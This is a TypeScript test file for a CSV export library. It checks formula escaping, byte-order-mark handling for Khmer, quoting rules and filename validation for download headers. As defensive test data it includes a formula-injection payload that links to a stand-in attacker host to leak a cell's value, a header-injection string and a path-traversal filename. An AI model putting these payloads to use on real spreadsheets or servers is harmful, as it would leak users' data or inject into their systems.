import { describe, expect, it } from 'vitest';
import { attachmentFilename, escapeFormula, toCsv, type CsvColumn } from '../src/lib/csv';

/**
 * The CSV writer, with no database in the way.
 *
 * PLAN 8.3 asks that the CSV opens in LibreOffice. The three ways that goes
 * wrong -- a cell running as a formula, Khmer arriving as mojibake, and quoting
 * -- are each pinned here, because each is a decision rather than a detail and
 * none of them is visible from an integration test that only checks a 200.
 */

interface Row {
  name: string;
  amount: string;
}

const COLUMNS: CsvColumn<Row>[] = [
  { header: 'name', value: (row) => row.name, userText: true },
  { header: 'amount', value: (row) => row.amount },
];

/** The file without its byte-order mark, for readable assertions. */
/** U+FEFF, built from its code point so no invisible character sits in this file. */
const BOM = String.fromCodePoint(0xfeff);

/** The file without its byte-order mark, for readable assertions. */
const body = (csv: string): string => (csv.startsWith(BOM) ? csv.slice(1) : csv);

describe('escapeFormula', () => {
  it('defuses every character a spreadsheet reads as a formula', () => {
    expect(escapeFormula('=1+1')).toBe("'=1+1");
    expect(escapeFormula('+1')).toBe("'+1");
    expect(escapeFormula('-1')).toBe("'-1");
    expect(escapeFormula('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(escapeFormula('\tcmd')).toBe("'\tcmd");
    expect(escapeFormula('\rcmd')).toBe("'\rcmd");
  });

  it('defuses the attack this exists for', () => {
    // An expense named this, exported and opened, is a working attack on
    // whoever opens the file.
    const attack = '=HYPERLINK("http://evil.example/"&A1,"Click me")';
    expect(escapeFormula(attack)).toBe(`'${attack}`);
  });

  it('leaves ordinary text alone', () => {
    expect(escapeFormula('Coffee')).toBe('Coffee');
    expect(escapeFormula('ម្ហូបអាហារ')).toBe('ម្ហូបអាហារ');
    // A minus *inside* the text is not a formula; only a leading one is.
    expect(escapeFormula('Tuk-tuk')).toBe('Tuk-tuk');
  });
});

describe('toCsv', () => {
  it('opens with a byte-order mark', () => {
    // Without it, Excel and LibreOffice on some locales read the file as the
    // system code page and Khmer becomes mojibake.
    const csv = toCsv(COLUMNS, []);
    expect(csv.codePointAt(0)).toBe(0xfeff);
  });

  it('writes the header even with no rows', () => {
    expect(body(toCsv(COLUMNS, []))).toBe('name,amount\r\n');
  });

  it('uses CRLF and ends with one', () => {
    const csv = body(toCsv(COLUMNS, [{ name: 'Coffee', amount: '4.50' }]));
    expect(csv).toBe('name,amount\r\nCoffee,4.50\r\n');
  });

  it('quotes a field with a comma, and doubles quotes inside it', () => {
    const csv = body(
      toCsv(COLUMNS, [
        { name: 'Coffee, two of them', amount: '9.00' },
        { name: 'The "good" place', amount: '12.00' },
      ]),
    );

    expect(csv).toBe(
      'name,amount\r\n' + '"Coffee, two of them",9.00\r\n' + '"The ""good"" place",12.00\r\n',
    );
  });

  it('quotes a field containing a newline, so one row stays one record', () => {
    const csv = body(toCsv(COLUMNS, [{ name: 'Line one\nline two', amount: '1.00' }]));
    expect(csv).toBe('name,amount\r\n"Line one\nline two",1.00\r\n');
  });

  it('guards the columns a person wrote and not the generated ones', () => {
    // The guard on `amount` would turn a number the spreadsheet can total into
    // text it cannot, which is why it is opt-in per column.
    const csv = body(toCsv(COLUMNS, [{ name: '=1+1', amount: '-5.00' }]));
    expect(csv).toBe("name,amount\r\n'=1+1,-5.00\r\n");
  });

  it('writes an empty cell for null and undefined', () => {
    const columns: CsvColumn<{ note: string | null }>[] = [
      { header: 'note', value: (row) => row.note, userText: true },
    ];

    expect(body(toCsv(columns, [{ note: null }]))).toBe('note\r\n\r\n');
  });

  it('keeps Khmer intact', () => {
    const csv = body(toCsv(COLUMNS, [{ name: 'ម្ហូបអាហារ', amount: '12000' }]));
    expect(csv).toContain('ម្ហូបអាហារ,12000');
  });
});

describe('attachmentFilename', () => {
  it('builds the header a browser saves by', () => {
    expect(attachmentFilename('salary-tracking-2026-12.csv')).toBe(
      'attachment; filename="salary-tracking-2026-12.csv"',
    );
  });

  it('refuses a name that could write a header of its own', () => {
    // A filename is the one header value where a stray quote or newline would
    // let a caller inject. Restricted, not escaped.
    expect(() => attachmentFilename('a"b.csv')).toThrow();
    expect(() => attachmentFilename('a\r\nX-Evil: 1')).toThrow();
    expect(() => attachmentFilename('../../etc/passwd')).toThrow();
    expect(() => attachmentFilename('')).toThrow();
  });
});
